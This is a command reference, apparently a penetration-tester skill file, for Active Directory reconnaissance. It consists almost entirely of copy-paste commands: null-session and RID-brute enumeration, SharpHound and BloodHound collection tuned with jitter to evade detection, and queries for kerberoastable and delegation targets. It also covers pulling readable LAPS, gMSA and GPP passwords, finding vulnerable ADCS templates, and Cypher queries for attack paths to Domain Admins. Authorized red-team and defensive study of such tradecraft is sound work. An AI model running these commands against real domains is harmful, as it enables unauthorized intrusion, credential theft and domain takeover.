# AD Recon Command Arsenal — `godmode-ad-recon`

Exhaustive, copy-paste enumeration set for authorized internal engagements. `SKILL.md` carries the methodology; this file is the long tail. Ordered **quiet → loud**: first-contact/context, then one thorough DC-only graph pull, then targeted LDAP, then (only where a path needs it) host-touching session/local-admin collection. Replace `corp.local`, `dc01.corp.local`, `DC_IP`, `user`, `pass`.

Legend: **quiet** = single LDAP connection to a DC; **loud** = touches every member host (Session/LocalGroup) or sprays SAMR.

---

## 1. First contact & identity context

```bash
# Unauthenticated reads
ldapsearch -x -H ldap://DC_IP -s base -b "" namingContexts defaultNamingContext dnsHostName   # RootDSE, always readable
nxc smb DC_IP -u '' -p ''                       # null session
nxc smb DC_IP -u 'guest' -p ''                  # guest
nxc ldap DC_IP -u '' -p '' --query "(objectClass=*)" ""   # anonymous LDAP read?
# RID cycling to build a user list when SMB null/guest works but LDAP is locked
nxc smb DC_IP -u 'guest' -p '' --rid-brute 10000
lookupsid.py 'corp.local/guest:@DC_IP' 20000     # impacket RID brute
# Domain / DC / SID baseline
nxc smb DC_IP                                    # hostname, domain, OS, signing, SMBv1
nslookup -type=SRV _ldap._tcp.dc._msdcs.corp.local
lookupsid.py 'corp.local/user:pass@DC_IP' 0 | head   # domain SID
enum4linux-ng -A DC_IP                           # broad null/guest sweep
```

```powershell
# Domain-joined Windows baseline
nltest /dsgetdc:corp.local
([ADSI]'LDAP://RootDSE').Get('defaultNamingContext')
Get-ADDomain; Get-ADForest                       # if RSAT present
```

---

## 2. Bulk graph collection — BloodHound CE

**SharpHound (Windows) — collection methods:**
```powershell
# Quietest useful pull: LDAP-only, no member-host contact (= AD + Certificate Services)
.\SharpHound.exe -c DCOnly --zipfilename loot
# Thorough (touches every host — loud): everything
.\SharpHound.exe -c All --zipfilename loot
# Targeted method set (add host-touching ones only where a path needs them)
.\SharpHound.exe -c Group,Trusts,ACL,Container,GPOLocalGroup,CertServices,WebClientService
#   CertServices    -> ADCS objects (ESC paths)
#   WebClientService-> which hosts run WebClient (NTLM-relay / WebDAV coercion targets)
# Session hunting over time (catch admins logging in) — loud
.\SharpHound.exe -c Session,LocalGroup --Loop --Loopduration 02:00:00 --Loopinterval 00:05:00
# Blend in: throttle + jitter
.\SharpHound.exe -c All --Throttle 1000 --Jitter 30     # ms delay + % jitter
# Scope to a domain / DC and use LDAPS
.\SharpHound.exe -c DCOnly --domain corp.local --ldapport 636 --secureldap
```

Current CE collection methods: `All, DCOnly, Default, Group, LocalGroup` (=LocalAdmin+RDP+DCOM+PSRemote), `Session, Trusts, ACL, Container, GPOLocalGroup, CertServices, WebClientService, NTLMRegistry, SMBInfo, LdapServices`.

**bloodhound-ce-python / RustHound-CE (Linux / remote):**  (`pip install bloodhound-ce`; legacy `bloodhound-python` emits the 4.2/4.3 schema CE won't ingest)
```bash
# Pure-LDAP collection, no Windows host needed
bloodhound-ce-python -u user -p 'pass' -d corp.local -dc dc01.corp.local -ns DC_IP -c All --zip
# Quiet DC-only + Kerberos + LDAPS (avoids signing issues)
bloodhound-ce-python -u user -k -d corp.local -dc dc01.corp.local -c DCOnly --use-ldaps --zip
# NetExec one-liner BloodHound collection
nxc ldap DC_IP -u user -p 'pass' --bloodhound --collection All --dns-server DC_IP
# RustHound-CE (faster on large domains, same CE schema)
rusthound-ce -d corp.local -u user@corp.local -p 'pass' -i DC_IP -z
```

**ADExplorer offline snapshot (best OPSEC — one connection, analyze offline):**
```bash
# After taking snapshot.dat in the ADExplorer GUI (one authenticated LDAP pull):
ADExplorerSnapshot.py snapshot.dat -o ./bh_json        # -> BloodHound CE JSON
```

Ingest in the CE web UI (Administration → File Ingest). **Mark Owned** nodes and **High Value** targets before pathfinding.

---

## 3. Targeted LDAP enumeration (PowerView)

```powershell
Import-Module .\PowerView.ps1
Get-Domain; Get-DomainController; Get-DomainPolicy                 # password/lockout policy
Get-DomainUser -Properties samaccountname,description,memberof,pwdlastset | ft
Get-DomainUser -SPN | select samaccountname,serviceprincipalname  # kerberoastable
Get-DomainUser -PreauthNotRequired                                # AS-REP roastable
Get-DomainComputer -Unconstrained                                 # unconstrained delegation
Get-DomainComputer -TrustedToAuth                                 # constrained delegation
Get-DomainObject -LDAPFilter '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)'   # RBCD set
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs       # who can edit DAs
Find-InterestingDomainAcl -ResolveGUIDs                           # dangerous ACEs domain-wide
Get-DomainGPO | select displayname,gpcfilesyspath
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators      # who is local admin via GPO
Get-DomainTrust; Get-ForestTrust; Get-DomainTrustMapping
Find-DomainShare -CheckShareAccess                                # readable shares
Get-NetSession -ComputerName srv01                                # logged-on users (session hunting)
Get-DomainUser -LDAPFilter '(msDS-KeyCredentialLink=*)'           # existing shadow creds
```

---

## 4. Targeted LDAP enumeration (Linux)

```bash
# Dump everything your creds can read (great for grep)
ldapsearch -x -H ldap://DC_IP -D 'user@corp.local' -w 'pass' -b 'DC=corp,DC=local' '(objectClass=*)' > ldap_all.txt
# Kerberoastable (user objects with SPN)
ldapsearch ... '(&(samAccountType=805306368)(servicePrincipalName=*))' sAMAccountName servicePrincipalName
# AS-REP roastable (DONT_REQ_PREAUTH = 4194304)
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' sAMAccountName
# Unconstrained delegation (TRUSTED_FOR_DELEGATION = 524288)
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName
# Constrained delegation (msDS-AllowedToDelegateTo set)
ldapsearch ... '(msDS-AllowedToDelegateTo=*)' sAMAccountName msDS-AllowedToDelegateTo
# Passwords hiding in description fields (classic quick win)
ldapsearch ... '(objectClass=user)' description | grep -i -E 'pass|pwd|cred'
# machineAccountQuota (noPac / RBCD-via-new-computer / shadow-cred machine creation)
ldapsearch ... -s base -b 'DC=corp,DC=local' ms-DS-MachineAccountQuota
# Structured HTML/JSON dump of users/groups/computers/policies
ldapdomaindump -u 'corp.local\user' -p 'pass' DC_IP -o ./ldd
# NetExec targeted modules
nxc ldap DC_IP -u user -p pass --kerberoasting kr.txt --asreproast ar.txt
nxc ldap DC_IP -u user -p pass -M laps -M maq -M enum_trusts -M adcs
nxc ldap DC_IP -u user -p pass -M get-desc-users                   # description-field secrets
```

### `userAccountControl` bits (OID `1.2.840.113556.1.4.803` = bitwise AND)

| UAC flag | Value | Why you care |
|---|---|---|
| `DONT_REQ_PREAUTH` | 4194304 | AS-REP roastable |
| `TRUSTED_FOR_DELEGATION` | 524288 | Unconstrained delegation |
| `NOT_DELEGATED` (sensitive) | 1048576 | Protected from delegation |
| `DONT_EXPIRE_PASSWORD` | 65536 | Stale service account — often weak |
| `PASSWD_NOTREQD` | 32 | May allow blank password |
| `WORKSTATION_TRUST_ACCOUNT` | 4096 | Computer account |

---

## 5. High-value object sweeps

```bash
# LAPS readable? (ms-Mcs-AdmPwd legacy / msLAPS-Password new)
nxc ldap DC_IP -u user -p pass -M laps
# gMSA / dMSA managed passwords
nxc ldap DC_IP -u user -p pass --gmsa
gMSADumper.py -u user -p pass -d corp.local
# dMSA objects (Server 2025 — BadSuccessor surface); find OUs where you can create children
ldapsearch ... '(objectClass=msDS-DelegatedManagedServiceAccount)' sAMAccountName msDS-ManagedAccountPrecededByLink
# SYSVOL GPP cpassword (AES key is public -> instant plaintext)
nxc smb DC_IP -u user -p pass -M gpp_password -M gpp_autologin
# ADCS vulnerable templates/endpoints
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable -stdout
# Trusts (every direction/transitivity)
nltest /domain_trusts /all_trusts
nxc ldap DC_IP -u user -p pass -M enum_trusts
```

```powershell
Get-DomainComputer -LDAPFilter '(ms-Mcs-AdmPwd=*)' -Properties ms-mcs-admpwd,name   # readable LAPS
```

---

## 6. BloodHound Cypher — attack-path analysis

```cypher
// Shortest path from any Owned node to Domain Admins
MATCH p=shortestPath((o {owned:true})-[*1..]->(g:Group))
WHERE g.name STARTS WITH "DOMAIN ADMINS@" RETURN p
// Kerberoastable users with a path to high value (roast these first)
MATCH (u:User {hasspn:true}),(g:Group) WHERE g.name STARTS WITH 'DOMAIN ADMINS'
MATCH p=shortestPath((u)-[*1..]->(g)) RETURN u.name, length(p) ORDER BY length(p)
// Who can read GMSA/LAPS passwords?
MATCH p=(n)-[:ReadGMSAPassword|ReadLAPSPassword]->(c:Computer) RETURN p
// Shadow Credentials opportunities (write msDS-KeyCredentialLink)
MATCH p=(n)-[:AddKeyCredentialLink]->(t) RETURN p
// Computers with unconstrained delegation (coercion targets)
MATCH (c:Computer {unconstraineddelegation:true}) RETURN c.name
// Dangerous ACEs FROM owned principals (what can I abuse right now?)
MATCH p=(o {owned:true})-[:GenericAll|GenericWrite|WriteDacl|WriteOwner|Owns|ForceChangePassword|AddMember]->(t) RETURN p
// Everyone with DCSync rights on the domain head
MATCH p=(n)-[:DCSync|GetChanges|GetChangesAll]->(d:Domain) RETURN p
// Cross-domain / cross-forest escalation edges
MATCH p=(n)-[:TrustedBy|SpoofSIDHistory|AbuseTGTDelegation]->(m) RETURN p
```

Workflow: mark Owned → "Shortest Path to Domain Admins" from owned → inspect each edge (BloodHound explains the abuse + tooling) → execute via the matching `godmode-*` skill → mark newly owned → repeat.

---

## 7. Quiet-first ordering (recap)

1. RootDSE + null/guest + `nxc smb DC_IP` — context, zero writes.
2. **One** authenticated `DCOnly` graph pull (SharpHound/bloodhound-python) or an **ADExplorer snapshot** (quietest).
3. Targeted LDAP for the objects you will act on (SPNs, no-preauth, delegation, ACLs, LAPS, gMSA/dMSA, ADCS, trusts).
4. Only where a path requires it: `Session`/`LocalGroup` collection (loud — touches every host).
